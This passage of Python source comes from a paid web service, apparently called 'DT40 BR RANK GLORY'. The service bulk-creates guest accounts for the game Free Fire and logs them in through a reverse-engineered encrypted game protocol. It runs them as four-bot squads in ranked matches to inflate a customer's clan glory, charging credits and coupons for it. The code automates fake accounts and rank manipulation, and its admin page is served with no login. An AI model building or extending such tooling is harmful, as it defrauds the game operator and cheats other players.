            "peers": {},
            "members": set(),
            "leader_uid": None,
            "group_id": group_id,
            "team_code": None,
            "status": "LOBBY",
        }

    team_state = _team_states[group_id]
    key = account_data.get("aes_ak", AES_KEY)
    iv = account_data.get("iv_i", AES_IV)

    play_matches = []

    # Team coordinator for Squad Leader
    async def _team_coordinator(writer: asyncio.StreamWriter):
        try:
            deadline = time.time() + TEAM_PEER_WAIT_TIMEOUT
            while time.time() < deadline:
                async with team_state["lock"]:
                    n = len(team_state["peers"])
                if n >= TEAM_BOTS or bot_state.is_paused(uid_str):
                    break
                await asyncio.sleep(0.05)

            async with team_state["lock"]:
                is_leader = (team_state["leader_uid"] == uid_str)
                peers_copy = dict(team_state["peers"])

            if not is_leader:
                return

            bot_state.log(f"[TEAM {group_id}] {uid_str} is Squad Leader! Creating BR squad...", "success")
            await asyncio.sleep(TEAM_READY_DELAY)

            # Send DT40 BR Ranked Create Team Packet
            pkt = DT40_create_team(key, iv, region=region)
            if not writer.is_closing():
                writer.write(pkt)
                await writer.drain()

            await asyncio.sleep(TEAM_CREATE_WAIT)

            # Invite other 3 bots in group
            invite_targets = [int(p["account_id"]) for u, p in peers_copy.items() if u != uid_str and str(p.get("account_id")).isdigit()]
            for tuid in invite_targets:
                try:
                    inv = invite_player_in_team(tuid, key, iv, region=region)
                    if not writer.is_closing():
                        writer.write(inv)
                        await writer.drain()
                    bot_state.log(f"[TEAM {group_id}] Invited bot UID {tuid}", "info")
                except Exception:
                    pass
                await asyncio.sleep(0.02)

            # Loop sending ready and match start without spamming active search
            last_start_at = 0.0
            while not bot_state.is_paused(uid_str):
                if (time.time() - last_start_at) >= 12.0:
                    try:
                        rdy = ready_for_game(int(account_id), key, iv, region=region)
                        if not writer.is_closing():
                            writer.write(rdy)
                            await writer.drain()
                        await asyncio.sleep(0.15)
                        # Start BR Match
                        sm = DT40_start_match(int(account_id), key, iv, region=region)
                        if not writer.is_closing():
                            writer.write(sm)
                            await writer.drain()
                            last_start_at = time.time()
                            bot_state.log(f"[TEAM {group_id}] BR Match Search Started by Leader {uid_str}", "info")
                    except Exception:
                        pass
                await asyncio.sleep(0.5)

        except asyncio.CancelledError:
            pass
        except Exception as e:
            bot_state.log(f"Coordinator error: {e}", "error")

    # Gateway TCP Loop & Match Listener
    ka_task = None
    coord_task = None
    writer = None
    try:
        addrs = str(account_data.get("functional_addrs") or "202.81.106.94:39699").strip()
        if ":" in addrs:
            server_host, sport_s = addrs.split(":", 1)
            server_port = int(sport_s)
        else:
            server_host = addrs
            server_port = 39699

        rip = await resolve_host_cloudflare(server_host)
        reader, writer = await asyncio.wait_for(asyncio.open_connection(rip, server_port, family=socket.AF_INET), timeout=8.0)
        bot_state.register_writer(uid_str, writer)
        optimize_tcp_socket(writer.get_extra_info("socket"))

        # Send TCP Online startup token packet (identical to DT40FASTGG reference logic)
        tcp_online = await build_tcp_startup_packet(
            account_id=account_id,
            token=account_data.get("token") or "",
            server_time=account_data.get("server_time") or int(time.time()),
            key=key,
            iv=iv,
            region=region,
            typ="OnLine"
        )
        writer.write(bytes.fromhex(tcp_online))
        await writer.drain()

        # Send initial keepalive
        ka = await send_keep_alive(region)
        if ka:
            writer.write(ka)
            await writer.drain()

        bot_state.log(f"[GATEWAY] Connected: {uid_str} (IP: {rip}:{server_port})", "success")
        bot_state.update_status(uid_str, "ONLINE")

        async def _keepalive_loop():
            while not bot_state.is_paused(uid_str):
                await asyncio.sleep(3.0)
                try:
                    if writer and not writer.is_closing():
                        ka_pkt = await send_keep_alive(region)
                        if ka_pkt:
                            writer.write(ka_pkt)
                            await writer.drain()
                except Exception:
                    break

        ka_task = asyncio.create_task(_keepalive_loop())

        async with team_state["lock"]:
            team_state["peers"][uid_str] = {"writer": writer, "account_id": account_id}
            if team_state["leader_uid"] is None or uid_str < str(team_state["leader_uid"]):
                team_state["leader_uid"] = uid_str

        # Launch Squad Coordinator if leader
        coord_task = asyncio.create_task(_team_coordinator(writer))

        # Main read loop (with Free Fire TCP frame reassembly)
        recv_buf = bytearray()
        async def _read_next_frame():
            while True:
                if len(recv_buf) >= 5:
                    if recv_buf[1] == 0:
                        flen = int.from_bytes(recv_buf[2:5], "big")
                        total_len = 5 + flen
                        if 0 < flen <= 65536:
                            while len(recv_buf) < total_len:
                                more = await asyncio.wait_for(reader.read(8192), timeout=2.0)
                                if not more:
                                    return b""
                                recv_buf.extend(more)
                            frame = bytes(recv_buf[:total_len])
                            del recv_buf[:total_len]
                            return frame
                    frame = bytes(recv_buf)
                    recv_buf.clear()
                    return frame
                if recv_buf:
                    try:
                        more = await asyncio.wait_for(reader.read(8192), timeout=0.15)
                        if not more:
                            return b""
                        recv_buf.extend(more)
                        continue
                    except asyncio.TimeoutError:
                        frame = bytes(recv_buf)
                        recv_buf.clear()
                        return frame
                chunk = await asyncio.wait_for(reader.read(8192), timeout=1.0)
                if not chunk:
                    return b""
                recv_buf.extend(chunk)

        while not bot_state.is_paused(uid_str):
            try:
                data = await _read_next_frame()
            except asyncio.TimeoutError:
                continue
            if not data:
                break

            hex_data = data.hex()

            # Handle Team Invite (CMD 0500)
            if hex_data.startswith("05") and len(data) > 10:
                try:
                    # Accept invite if received from leader
                    if team_state["leader_uid"] != uid_str:
                        acc = accept_team_invite(int(team_state["leader_uid"] or 0), group_id, key, iv, region=region)
                        if not writer.is_closing():
                            writer.write(acc)
                            await writer.drain()
                        rdy = ready_for_game(int(account_id), key, iv, region=region)
                        if not writer.is_closing():
                            writer.write(rdy)
                            await writer.drain()
                        bot_state.log(f"[TEAM {group_id}] {uid_str} Accepted Squad Invite", "success")
                except Exception:
                    pass
                continue

            # Handle Match Found (CMD 0300)
            if hex_data.startswith("0300") and len(data) >= 150:
                bot_state.log(f"[MATCH FOUND] Gateway dispatched match to {uid_str}!", "success")
                try:
                    body = data[5:]
                    dec = decode_protobuf_dict(body)
                    r5 = dec.get("5", {}).get("data", {}) if isinstance(dec.get("5"), dict) else {}
                    server_ip_port = r5.get("2", {}).get("data")
                    udp_key = r5.get("3", {}).get("data")
                    token = r5.get("4", {}).get("data")
                    match_code = dec.get("42", {}).get("data") or r5.get("42", {}).get("data") or "30142"
                    block_val = r5.get("1", {}).get("data") or 0

                    if server_ip_port and udp_key and token:
                        thunder, sharma = await build_match_startup_packets(
                            token=token,
                            udp_key=udp_key,
                            match_code=match_code,
                            account_id=account_id,
                            block_val=block_val,
                            server_ip=server_ip_port,
                            region=region,
                            client_version="1.132.21",
                        )

                        match_index = await _inc_match(uid_str)
                        bot_state.increment_match_started()
                        bot_state.update_status(uid_str, "IN_MATCH", await _get_match_count(uid_str))

                        new_match = asyncio.create_task(play_game(
                            server_ip_port=server_ip_port,
                            thunder=thunder,
                            sharma=sharma,
                            udp_key=udp_key,
                            match_code=match_code,
                            account_id=account_id,
                            player_region=region,
                            client_version="1.132.21",
                            key=key,
                            iv=iv,
                            match_index=match_index,
                            on_match_complete=lambda: refresh_account_profile(account_data),
                        ))
                        play_matches.append(new_match)
                except Exception as me:
                    bot_state.log(f"Match parsing error: {me}", "error")

        if coord_task and not coord_task.done():
            coord_task.cancel()
        if ka_task and not ka_task.done():
            ka_task.cancel()
        if writer and not writer.is_closing():
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:
                pass

    except Exception as e:
        bot_state.log(f"Worker session error for {uid_str}: {e}", "error")
    finally:
        bot_state.update_status(uid_str, "OFFLINE")
        async with team_state["lock"]:
            team_state["peers"].pop(uid_str, None)


async def account_loop_guest(uid: str, password: str, region_override: Optional[str] = None,
                             clan_override: Optional[str] = None, group_id: str = "default"):
    uid_str = str(uid)
    bot_state.account_workers[uid_str] = asyncio.current_task()
    while True:
        try:
            bot_state.update_status(uid_str, "CONNECTING")
            ad = await process_account_uid_pass(uid_str, password, region_override)
            if ad == "BANNED":
                bot_state.update_status(uid_str, "ERROR")
                bot_state.log(f"[BANNED] Account {uid_str} banned — stopping worker", "error")
                break
            if not ad:
                bot_state.log(f"Login failed for {uid_str}. Retrying in 2s...", "warning")
                await asyncio.sleep(2)
                continue

            bot_state.log(f"[AUTHENTICATED] {uid_str} ({ad.get('nickname')}) | Group: {group_id}", "success")
            await run_account_worker(ad, uid_str, region_override, clan_override, group_id=group_id)
            await asyncio.sleep(0.15)

        except asyncio.CancelledError:
            bot_state.update_status(uid_str, "OFFLINE")
            break
        except Exception as e:
            bot_state.log(f"Loop error for {uid_str}: {e}", "error")
            await asyncio.sleep(1.5)


# ==================== FOUR-ACCOUNT SQUAD CREATION ====================
async def create_four_accounts(region: str, clan_id: str, count: int = 4, password_prefix: str = "DT40", owner_username: Optional[str] = None):
    bot_state.creating = True
    bot_state.create_progress = []
    bot_state.create_meta = {
        "active": True,
        "step": 1,
        "done": 0,
        "total": count,
        "region": region,
        "clan_id": str(clan_id),
        "started_at": time.time(),
        "stage_text": f"Connecting to {region} guest service...",
    }

    def _prog(s: str):
        bot_state.create_progress.append(s)
        bot_state.create_meta["stage_text"] = str(s)
        low = str(s).lower()
        if any(k in low for k in ("generated", "active guest", "account ", "saving", "token")):
            bot_state.create_meta["step"] = max(2, bot_state.create_meta.get("step", 2))
        import re as _re
        m = _re.search(r"(\d+)\s*/\s*(\d+)", str(s))
        if m:
            try:
                bot_state.create_meta["done"] = min(count, int(m.group(1)))
                bot_state.create_meta["step"] = 2
            except Exception:
                pass
        bot_state.log(s, "info")

    try:
        _prog(f"[DT40 GENERATOR] Initializing Active Guest Generation ({count} bots, Region: {region})...")
        bot_state.create_meta["step"] = 2
        bot_state.create_meta["stage_text"] = f"Generating accounts · 0 of {count}"
        loop = asyncio.get_running_loop()

        # Generate accounts via AccountGenerator in executor (Active mode: Level 2, 48 EXP)
        accounts = await loop.run_in_executor(
            None,
            lambda: AccountGenerator.generate_batch(
                count=count,
                region=region,
                prefix="DT40",
                active_mode=True,
                callback=_prog
            )
        )

        if not accounts:
            _prog("[ERR] Account generation failed. Please try again.")
            bot_state.create_meta["active"] = False
            return []

        bot_state.create_meta["done"] = len(accounts)
        bot_state.create_meta["step"] = 3
        bot_state.create_meta["stage_text"] = f"Preparing group for clan {clan_id}..."

        # Save to team file
        team_accounts = [
            {
                "uid": str(a["uid"]),
                "password": str(a["password"]),
                "account_id": str(a.get("account_id", "")),
                "nickname": str(a.get("name", "")),
                "jwt_token": str(a.get("jwt_token") or a.get("token") or ""),
                "server_url": _normalize_server_url(a.get("server_url"), region),
                "functional_addrs": str(a.get("functional_addrs") or ""),
                "informational_addrs": str(a.get("informational_addrs") or ""),
                "server_time": int(a.get("server_time") or time.time()),
                "aes_ak": a.get("aes_ak", ""),
                "iv_i": a.get("iv_i", "")
            }
            for a in accounts
        ]
        gid = save_team_file(clan_id, region, team_accounts)
        _prog(f"[TEAM SAVED] Created Group {gid} ({len(accounts)} bots)")

        # Pre-seed session cache with active tokens and real session keys (only when JWT exists)
        for a in accounts:
            uid_s = str(a["uid"])
            tok_val = a.get("jwt_token") or a.get("token")
            if not tok_val:
                continue
            ak_val = a.get("aes_ak")
            if isinstance(ak_val, str) and ak_val:
                try: ak_val = bytes.fromhex(ak_val)
                except Exception: ak_val = AES_KEY
            elif not isinstance(ak_val, (bytes, bytearray)):
                ak_val = AES_KEY

            iv_val = a.get("iv_i")
            if isinstance(iv_val, str) and iv_val:
                try: iv_val = bytes.fromhex(iv_val)
                except Exception: iv_val = AES_IV
            elif not isinstance(iv_val, (bytes, bytearray)):
                iv_val = AES_IV

            st_val = int(a.get("server_time") or time.time())

            entry = {
                "uid": uid_s,
                "password": str(a["password"]),
                "account_id": str(a.get("account_id") or uid_s),
                "nickname": str(a.get("name") or a.get("nickname") or f"DT40_{uid_s[-4:]}"),
                "region": region,
                "level": int(a.get("level", 2) or 2),
                "exp": int(a.get("exp", 48) or 48),
                "likes": 0,
                "token": tok_val,
                "server_url": _normalize_server_url(a.get("server_url"), region),
                "functional_addrs": a.get("functional_addrs") or ("" if str(region).upper() == "IND" else "202.81.106.94:39699"),
                "informational_addrs": a.get("informational_addrs") or ("" if str(region).upper() == "IND" else "202.81.106.13:39801"),
                "access_token": a.get("access_token"),
                "auth_type": "guest",
                "auth_uid": uid_s,
                "auth_password": str(a["password"]),
                "release_version": "OB55",
                "client_version": "1.132.21",
                "aes_ak": ak_val,
                "iv_i": iv_val,
                "server_time": st_val,
            }
            _existing_c = br_engine.cache_get(uid_s) or cache_get(uid_s)
            if not entry.get("access_token") and isinstance(_existing_c, dict) and _existing_c.get("access_token"):
                entry["access_token"] = _existing_c["access_token"]
            if entry.get("access_token"):
                cache_set(uid_s, entry)
                br_engine.cache_set(uid_s, entry)

        # Launch workers for each bot
        _prog(f"[LAUNCH] Launching {len(accounts)} BR Glory bot workers into lobby...")
        for i, a in enumerate(accounts):
            uid_s = str(a["uid"])
            acc_id_s = str(a.get("account_id") or uid_s)
            bot_state.register_account(
                uid=acc_id_s,
                nickname=str(a.get("name") or a.get("nickname") or f"DT40_{uid_s[-4:]}"),
                region=region,
                level=int(a.get("level", 2) or 2),
                exp=int(a.get("exp", 48) or 48),
                likes=0,
                token=a.get("jwt_token") or a.get("token"),
                auth_uid=uid_s,
                group_id=gid,
                clan_id=str(clan_id),
            )
            bot_state.update_status(acc_id_s, "CONNECTING", 0)
            task = asyncio.create_task(br_engine.account_loop_guest(
                uid_s, a["password"],
                region_override=region, clan_override=clan_id,
                group_id=gid
            ))
            bot_state.account_workers[uid_s] = task
            _prog(f"   [OK] Bot worker {i+1}/{len(accounts)} active (UID: {a['uid']})")

        bot_state.create_meta["stage_text"] = f"Group ready · {len(accounts)}/{count} bots live!"
        _prog(f"[READY] All {len(accounts)} DT40 BR Rank Glory bots active & matchmaking!")
        return accounts

    except Exception as e:
        _prog(f"[ERR] Error during squad creation: {e}")
        return []
    finally:
        bot_state.creating = False
        bot_state.create_meta["active"] = False


# ==================== WEB HANDLERS & ROUTING ====================
async def serve_index(request):
    path = os.path.join(TEMPLATES_DIR, "index.html")
    if os.path.exists(path):
        with open(path, "r", encoding="utf-8") as f:
            return aiohttp.web.Response(text=f.read(), content_type="text/html")
    return aiohttp.web.Response(text="<h1>DT40 CONTROL CENTER</h1><p>index.html not found</p>", content_type="text/html")


async def serve_dashboard(request):
    path = os.path.join(TEMPLATES_DIR, "dashboard.html")
    if os.path.exists(path):
        with open(path, "r", encoding="utf-8") as f:
            return aiohttp.web.Response(text=f.read(), content_type="text/html")
    return aiohttp.web.Response(text="<h1>DT40 GLORY DASHBOARD</h1><p>dashboard.html not found</p>", content_type="text/html")


async def serve_login(request):
    path = os.path.join(TEMPLATES_DIR, "login.html")
    if os.path.exists(path):
        with open(path, "r", encoding="utf-8") as f:
            return aiohttp.web.Response(text=f.read(), content_type="text/html")
    return aiohttp.web.Response(text="<h1>DT40 GLORY LOGIN</h1><p>login.html not found</p>", content_type="text/html")


async def serve_admin(request):
    path = os.path.join(TEMPLATES_DIR, "admin.html")
    if os.path.exists(path):
        with open(path, "r", encoding="utf-8") as f:
            return aiohttp.web.Response(text=f.read(), content_type="text/html")
    return aiohttp.web.Response(text="<h1>DT40 GLORY ADMIN</h1><p>admin.html not found</p>", content_type="text/html")
    
async def serve_admin_root(request):
    """Root handler for the admin-only server on port 40000.
    Serves admin.html directly — no redirect, no login screen."""
    return await serve_admin(request)


async def api_ping(request):
    return aiohttp.web.json_response({"pong": True, "app": "DT40 BR RANK GLORY", "version": "OB55"})


def _resolve_weekly_baseline(ch: dict, cur_t: int, cur_w: int) -> int:
    """Resolve the initial weekly glory baseline for Started Glory / Was display."""
    if ch.get("weekly_baseline_locked"):
        init_w = int(ch.get("initial_weekly_glory") or 0)
        if init_w > 0:
            return init_w

    init_w = ch.get("initial_weekly_glory")
    if init_w is not None and int(init_w or 0) > 0:
        return int(init_w)

    init_t = int(ch.get("initial_total_glory") or 0)
    if cur_w <= 0:
        return 0

    if cur_t > 0 and cur_t == cur_w and 0 < init_t <= cur_w:
        return init_t

    if init_t > 0 and cur_t >= init_t:
        derived = cur_w - (cur_t - init_t)
        if derived > 0:
            return derived

    nz = [int(p.get("weekly_glory") or 0) for p in (ch.get("history") or []) if int(p.get("weekly_glory") or 0) > 0]
    if nz and nz[0] < cur_w:
        return nz[0]

    return 0


async def api_stats(request):
    accs = list(bot_state.accounts.values())
    online = sum(
        1 for a in accs
        if not a.get("is_paused")
        and any(k in str(a.get("status", "")).upper() for k in ("ONLINE", "IN_MATCH", "SEARCHING", "IN_TEAM", "JOINING", "CONNECTING"))
    )
    active_matches = sum(int(a.get("active_matches", 0) or 0) for a in accs)
    uptime = max(1, int(time.time() - bot_state.start_time))
    uptime_h = max(0.016, uptime / 3600.0)
    clan_hist = _load_clan_history()
    teams_raw = load_all_team_files()
    clan_summaries = {}
    for cid in {str(t.get("clan_id") or "") for t in teams_raw if t.get("clan_id")}:
        ch = clan_hist.get(cid, {})
        latest = dict(_clan_info_cache.get(cid, {}).get("data") or ch.get("last_info") or {})
        if not latest:
            latest = {
                "clan_id": cid,
                "clan_name": f"Guild {cid}",
                "level": 1,
                "member_count": 0,
                "capacity": 55,
                "captain_uid": 0,
                "slogan": "",
                "total_glory": 0,
                "weekly_glory": 0,
                "initial_total_glory": 0,
                "initial_weekly_glory": 0,
                "weekly_baseline_locked": False,
                "total_gained": 0,
                "weekly_gained": 0,
                "history": [],
                "sync_ok": False,
                "updated_at": 0,
            }
        else:
            cur_t = int(latest.get("total_glory", 0) or 0)
            cur_w = int(latest.get("weekly_glory", 0) or 0)
            init_t = int(ch.get("initial_total_glory") or cur_t or 0)
            init_w = _resolve_weekly_baseline(ch, cur_t, cur_w)
            locked_w = bool(ch.get("weekly_baseline_locked"))
            latest["initial_total_glory"] = init_t
            latest["initial_weekly_glory"] = init_w
            latest["weekly_baseline_locked"] = locked_w
            latest["total_gained"] = max(0, cur_t - init_t) if init_t > 0 else 0
            latest["weekly_gained"] = max(0, cur_w - init_w) if (locked_w or init_w > 0 or (init_t > 0 and cur_t >= init_t)) else 0
            latest["history"] = ch.get("history", [])[-40:]
            latest["sync_ok"] = bool(latest.get("sync_ok", ch.get("last_sync_ok", False)))
            latest["updated_at"] = int(latest.get("updated_at") or ch.get("last_sync_at") or 0)
        clan_summaries[cid] = latest

    real_weekly_glory = sum(int(c.get("weekly_glory", 0) or 0) for c in clan_summaries.values())
    real_weekly_gained = sum(int(c.get("weekly_gained", 0) or 0) for c in clan_summaries.values())
    real_bots_glory = 0
    enriched_accs = []
    for a in accs:
        ac = dict(a)
        cid_a = str(ac.get("clan_id") or "")
        uid_a = str(ac.get("uid") or "")
        auid_a = str(ac.get("auth_uid") or "")
        mg_map = (clan_hist.get(cid_a, {}) or {}).get("member_glory", {})
        if not mg_map and cid_a in clan_summaries:
            mg_map = clan_summaries[cid_a].get("member_glory", {}) or {}
        if mg_map:
            b_glory = int(mg_map.get(uid_a) or mg_map.get(auid_a) or 0)
        else:
            b_glory = int(ac.get("clan_glory") or 0)
        ac["clan_glory"] = b_glory
        real_bots_glory += b_glory
        enriched_accs.append(ac)

    data = {
        "accounts": enriched_accs,
        "logs": bot_state.logs[-150:],
        "total_accounts": len(enriched_accs),
        "total_online": online,
        "total_matches": bot_state.total_matches,
        "total_matches_started": bot_state.matches_started,
        "total_active_matches": active_matches,
        "total_gained_exp": bot_state.total_exp_gained,
        "total_glory": real_weekly_glory if real_weekly_glory > 0 else real_bots_glory,
        "real_weekly_glory": real_weekly_glory,
        "real_weekly_gained": real_weekly_gained,
        "real_bots_glory": real_bots_glory,
        "uptime": uptime,
        "exp_per_hour": int(bot_state.total_exp_gained / uptime_h),
        "matches_per_hour": int(bot_state.matches_started / uptime_h),
        "creating": bot_state.creating,
        "create_meta": bot_state.create_meta,
        "create_progress": bot_state.create_progress[-30:],
        "team_size": sum(len(ts["peers"]) for ts in _team_states.values()),
        "max_concurrent_matches": br_engine.MAX_CONCURRENT_MATCHES,
        "clans": clan_summaries,
    }
    return aiohttp.web.Response(
        text=json.dumps(data, default=str, ensure_ascii=False),
        content_type="application/json",
        charset="utf-8"
    )


async def api_state(request):
    data = {
        "creating": bot_state.creating,
        "create_meta": bot_state.create_meta,
        "create_progress": bot_state.create_progress[-40:],
        "accounts": list(bot_state.accounts.values()),
        "team_groups": list(_team_states.keys()),
    }
    return aiohttp.web.json_response(data)


async def api_progress(request):
    return aiohttp.web.json_response({
        "creating": bot_state.creating,
        "create_meta": bot_state.create_meta,
        "create_progress": bot_state.create_progress[-50:],
    })


async def api_logs_clear(request):
    bot_state.logs = []
    return aiohttp.web.json_response({"ok": True})


async def api_create_team(request):
    try:
        body = await request.json()
        region = str(body.get("region", "BD")).upper()
        clan_id = str(body.get("clan_id", "")).strip() or "3101807266"
        count = int(body.get("count", 4))
        if bot_state.creating:
            return aiohttp.web.json_response({"ok": False, "error": "Creation already in progress"})
        count = max(1, min(4, count))
        asyncio.create_task(create_four_accounts(region, clan_id, count, "DT40"))
        return aiohttp.web.json_response({"ok": True, "msg": f"Creating {count} DT40 bots for {region}..."})
    except Exception as e:
        return aiohttp.web.json_response({"ok": False, "error": str(e)})


async def api_account_add(request):
    try:
        body = await request.json()
        uid = str(body.get("uid", "")).strip()
        pwd = str(body.get("password", "")).strip()
        if not uid or not pwd:
            return aiohttp.web.json_response({"status": "error", "error": "UID and password required"})
        task = asyncio.create_task(br_engine.account_loop_guest(uid, pwd))
        bot_state.account_workers[uid] = task
        return aiohttp.web.json_response({"status": "ok"})
    except Exception as e:
        return aiohttp.web.json_response({"status": "error", "error": str(e)})


async def api_account_delete(request):
    try:
        body = await request.json()
        uid = str(body.get("uid", "")).strip()
        auth_uid = str(body.get("auth_uid", "")).strip()
        for k in (uid, auth_uid, bot_state.game_to_auth_id.get(uid), bot_state.auth_to_game_id.get(uid)):
            if not k:
                continue
            if k in bot_state.account_workers:
                bot_state.account_workers[k].cancel()
                bot_state.account_workers.pop(k, None)
            bot_state.accounts.pop(k, None)
            cache_invalidate(k)
            try:
                br_engine.cache_invalidate(k)
            except Exception:
                pass
        return aiohttp.web.json_response({"status": "ok"})
    except Exception as e:
        return aiohttp.web.json_response({"status": "error", "error": str(e)})


async def api_account_refresh(request):
    try:
        body = await request.json()
        uid = str(body.get("uid", "")).strip()
        asyncio.create_task(br_engine.refresh_account_profile(bot_state._resolve_uid(uid)))
        return aiohttp.web.json_response({"status": "ok"})
    except Exception as e:
        return aiohttp.web.json_response({"status": "error", "error": str(e)})


async def api_account_pause(request):
    try:
        body = await request.json()
        uid = str(body.get("uid", "")).strip()
        new_state = bot_state.toggle_pause(uid)
        return aiohttp.web.json_response({"status": "ok", "is_paused": new_state})
    except Exception as e:
        return aiohttp.web.json_response({"status": "error", "error": str(e)})


async def api_account_pause_all(request):
    try:
        accs = list(bot_state.accounts.keys())
        all_paused = all(bot_state.is_paused(u) for u in accs) if accs else False
        new_state = not all_paused
        for u in accs:
            bot_state.toggle_pause(u, new_state)
        return aiohttp.web.json_response({"status": "ok", "all_paused": new_state})
    except Exception as e:
        return aiohttp.web.json_response({"status": "error", "error": str(e)})


async def api_account_restart(request):
    try:
        body = await request.json()
        uid = str(body.get("uid", "")).strip()
        if not uid:
            return aiohttp.web.json_response({"ok": False, "error": "UID required"})
        resolved_key = bot_state._resolve_uid(uid)
        alt_auth = bot_state.game_to_auth_id.get(resolved_key) or uid
        for k in {uid, resolved_key, alt_auth}:
            if k in bot_state.account_workers:
                try:
                    bot_state.account_workers[k].cancel()
                except Exception:
                    pass
                bot_state.account_workers.pop(k, None)

        pwd = ""
        reg = None
        clan = None
        gid = "default"
        launch_uid = alt_auth
        for a in load_accounts():
            if str(a.get("uid")) in (uid, alt_auth) or str(a.get("account_id")) in (uid, resolved_key):
                pwd = a.get("password", "")
                launch_uid = str(a.get("uid") or launch_uid)
                break
        if not pwd:
            for t in load_all_team_files():
                for a in t.get("accounts", []):
                    if str(a.get("uid")) in (uid, alt_auth) or str(a.get("account_id")) in (uid, resolved_key):
                        pwd = str(a.get("password", ""))
                        reg = t.get("region")
                        clan = t.get("clan_id")
                        gid = str(t.get("group_id") or t.get("clan_id") or "default")
                        launch_uid = str(a.get("uid") or launch_uid)
                        break
                if pwd:
                    break
        if not pwd:
            cred = bot_state.account_credentials.get(uid) or bot_state.account_credentials.get(resolved_key) or {}
            pwd = str(cred.get("auth_password") or cred.get("password") or "")
            launch_uid = str(cred.get("auth_uid") or cred.get("uid") or launch_uid)
            reg = reg or cred.get("region")
        if pwd:
            task = asyncio.create_task(br_engine.account_loop_guest(
                launch_uid, pwd, region_override=reg, clan_override=clan, group_id=gid
            ))
            bot_state.account_workers[launch_uid] = task
            bot_state.update_status(resolved_key, "CONNECTING", 0)
            bot_state.log(f"[RESTART] Restarted bot worker for UID {launch_uid}", "info")
            return aiohttp.web.json_response({"ok": True, "message": f"Worker restarted for {launch_uid}"})
        return aiohttp.web.json_response({"ok": False, "error": "Account not found"})
    except Exception as e:
        return aiohttp.web.json_response({"ok": False, "error": str(e)})


# User Auth APIs
async def api_register(request):
    body = await request.json()
    u = str(body.get("username", "")).strip().lower()
    p = str(body.get("password", "")).strip()
    if not u or len(p) < 4:
        return aiohttp.web.json_response({"ok": False, "error": "Invalid username or password"})
    users = load_users()
    if u in users:
        return aiohttp.web.json_response({"ok": False, "error": "Username already exists"})
    users[u] = {
        "password": _hash_password(p),
        "is_admin": False,
        "credits": 20,
        "guilds": [],
        "created": time.time(),
    }
    save_users(users)
    return aiohttp.web.json_response({"ok": True})


async def api_login(request):
    body = await request.json()
    u = str(body.get("username", "")).strip().lower()
    p = str(body.get("password", "")).strip()
    users = load_users()
    user_rec = users.get(u)
    if not user_rec or user_rec.get("password") != _hash_password(p):
        return aiohttp.web.json_response({"ok": False, "error": "Invalid credentials"})
    tok = _make_session_token()
    _sessions[tok] = {"username": u, "is_admin": user_rec.get("is_admin", False)}
    resp = aiohttp.web.json_response({"ok": True, "is_admin": user_rec.get("is_admin", False)})
    resp.set_cookie("session", tok, max_age=86400 * 7, httponly=True)
    return resp


async def api_logout(request):
    tok = request.cookies.get("session")
    if tok and tok in _sessions:
        del _sessions[tok]
    resp = aiohttp.web.json_response({"ok": True})
    resp.del_cookie("session")
    return resp


async def api_me(request):
    s = _current_user(request)
    if not s:
        return aiohttp.web.json_response({"ok": False, "error": "Not authenticated"})
    users = load_users()
    user_rec = users.get(s["username"], {})
    return aiohttp.web.json_response({
        "ok": True,
        "username": s["username"],
        "is_admin": s.get("is_admin", False),
        "credits": user_rec.get("credits", 0),
        "guilds": user_rec.get("guilds", []),
    })


async def api_redeem(request):
    s = _current_user(request)
    if not s:
        return aiohttp.web.json_response({"ok": False, "error": "Not logged in"})
    body = await request.json()
    code = str(body.get("code", "")).strip().upper()
    coupons = load_coupons()
    if code not in coupons or coupons[code].get("used_by"):
        return aiohttp.web.json_response({"ok": False, "error": "Invalid or expired coupon"})
    credits = coupons[code].get("credits", 0)
    coupons[code]["used_by"] = s["username"]
    coupons[code]["used_at"] = time.time()
    save_coupons(coupons)
    users = load_users()
    users[s["username"]]["credits"] = users[s["username"]].get("credits", 0) + credits
    save_users(users)
    return aiohttp.web.json_response({"ok": True, "credits_added": credits, "new_balance": users[s["username"]]["credits"]})


async def api_start_guild(request):
    s = _current_user(request)
    if not s:
        return aiohttp.web.json_response({"ok": False, "error": "Not logged in"})
    body = await request.json()
    guild_id = str(body.get("clan_id") or body.get("guild_id", "")).strip()
    count = int(body.get("count", 4))
    region = str(body.get("region", "BD")).upper()
    if not guild_id:
        return aiohttp.web.json_response({"ok": False, "error": "Guild / Clan ID is required"})
    if bot_state.creating:
        return aiohttp.web.json_response({"ok": False, "error": "Another squad launch is already in progress. Wait a moment and retry."})
    users = load_users()
    u = users.get(s["username"])
    if not u or u.get("credits", 0) < count:
        return aiohttp.web.json_response({"ok": False, "error": f"Insufficient credits (Need {count}, Have {u.get('credits', 0)})"})
    u["credits"] -= count
    u.setdefault("guilds", []).append({
        "guild_id": guild_id,
        "clan_id": guild_id,
        "count": count,
        "region": region,
        "at": time.time()
    })
    save_users(users)
    asyncio.create_task(create_four_accounts(region, guild_id, count, "DT40", owner_username=s["username"]))
    return aiohttp.web.json_response({"ok": True, "credits_left": u["credits"]})


async def api_teams(request):
    teams = load_all_team_files()
    hist = _load_clan_history()
    now = time.time()
    first_sync_clans = set()
    stale_clans = set()
    for t in teams:
        cid = str(t.get("clan_id") or "")
        reg = str(t.get("region") or "BD").upper()
        if not cid:
            continue
        cached_c = _clan_info_cache.get(cid)
        ch_rec_pre = hist.get(cid, {})
        if not cached_c or not ch_rec_pre.get("last_sync_ok"):
            first_sync_clans.add((cid, reg))
        elif (now - cached_c.get("ts", 0)) >= _CLAN_CACHE_TTL:
            stale_clans.add((cid, reg))

    if first_sync_clans:
        try:
            await asyncio.wait_for(
                asyncio.gather(*(fetch_clan_info_live(c, region=r) for c, r in first_sync_clans), return_exceptions=True),
                timeout=5.0,
            )
            hist = _load_clan_history()
            now = time.time()
        except Exception:
            pass

    enriched = []
    for t in teams:
        t_copy = dict(t)
        cid = str(t.get("clan_id") or "")
        reg = str(t.get("region") or "BD").upper()
        cached_c = _clan_info_cache.get(cid)
        c_data = dict((cached_c or {}).get("data") or hist.get(cid, {}).get("last_info") or {})
        ch_rec = hist.get(cid, {})
        member_glory_map = ch_rec.get("member_glory", {})
        init_member_glory_map = ch_rec.get("initial_member_glory", {})

        bots_live = []
        active_list = []
        played_list = []
        total_exp_gained = 0
        group_member_glory = 0
        group_member_gained = 0
        alive = 0
        for a in t.get("accounts", []):
            auid = str(a.get("uid", ""))
            gid = str(a.get("account_id", "") or auid)
            live = bot_state.get_account(auid) or bot_state.get_account(gid)
            st = str(live.get("status") or "CONNECTING").upper()
